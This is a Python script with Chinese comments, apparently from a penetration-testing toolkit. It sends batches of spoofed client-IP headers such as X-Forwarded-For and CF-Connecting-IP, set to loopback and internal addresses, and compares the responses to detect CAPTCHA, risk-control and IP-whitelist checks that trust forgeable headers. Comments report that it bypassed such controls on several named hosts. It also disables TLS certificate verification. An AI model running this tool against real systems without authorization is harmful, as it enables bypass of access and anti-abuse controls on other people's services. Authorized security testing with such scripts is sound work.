#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# xff_probe.py - XFF/头注入批量测试 (chrome-hack 2026-08-23 固化)
# 用法: python xff_probe.py <url> [--headers h1,h2] [--keys url,path,param]
# 目的: 检测验证码/风控/IP白名单是否信任客户端可伪造的头(伪造头被信任 = 单头穿透)
# 实战: XFF 127.0.0.1 穿透 www safe/captcha + b2btest 风控 + gmd IP白名单 (3 个 HIGH 根因)
import ssl, urllib.request, urllib.parse, sys, time, json

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/<IP>"

# 内网段伪造值
XFF_VALUES = ["127.0.0.1", "<IP>", "<IP>", "<IP>"]
HEADERS = ["X-Forwarded-For", "X-Real-IP", "X-Client-IP", "X-Originating-IP", "X-Remote-IP", "CF-Connecting-IP"]

def req(url, extra_headers=None):
    h = {"User-Agent": UA, "X-Requested-With": "XMLHttpRequest"}
    if extra_headers:
        h.update(extra_headers)
    r = urllib.request.Request(url, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=15, context=ctx) as resp:
            return resp.status, resp.read(500).decode("utf-8", "replace"), resp.geturl()
    except urllib.error.HTTPError as e:
        return e.code, e.read(300).decode("utf-8", "replace"), e.geturl() if hasattr(e, "geturl") else ""
    except Exception as e:
        return 0, str(e)[:80], ""

def main():
    if len(sys.argv) < 2:
        print(__doc__); sys.exit(1)
    url = sys.argv[1]
    # 基线(无伪造头)
    s0, b0, u0 = req(url)
    print("[*] 基线(无头): %s len=%d url=%s" % (s0, len(b0), u0[:80]))
    print("[*] 基线 body: %s" % b0[:150])
    print()
    for hv in XFF_VALUES:
        for hn in HEADERS:
            s, b, u = req(url, {hn: hv})
            # 与基线对比: 状态码变化 / body 长度差异 >50 / 重定向变化
            diff = (s != s0) or (abs(len(b) - len(b0)) > 50) or (u != u0)
            if diff:
                print("[!!!] %s: %s -> %d len=%d (基线 %d len=%d)" % (hn, hv, s, len(b), s0, len(b0)))
                print("      body: %s" % b[:120])
                print("      url: %s" % u[:80])
            time.sleep(0.4)

if __name__ == "__main__":
    main()
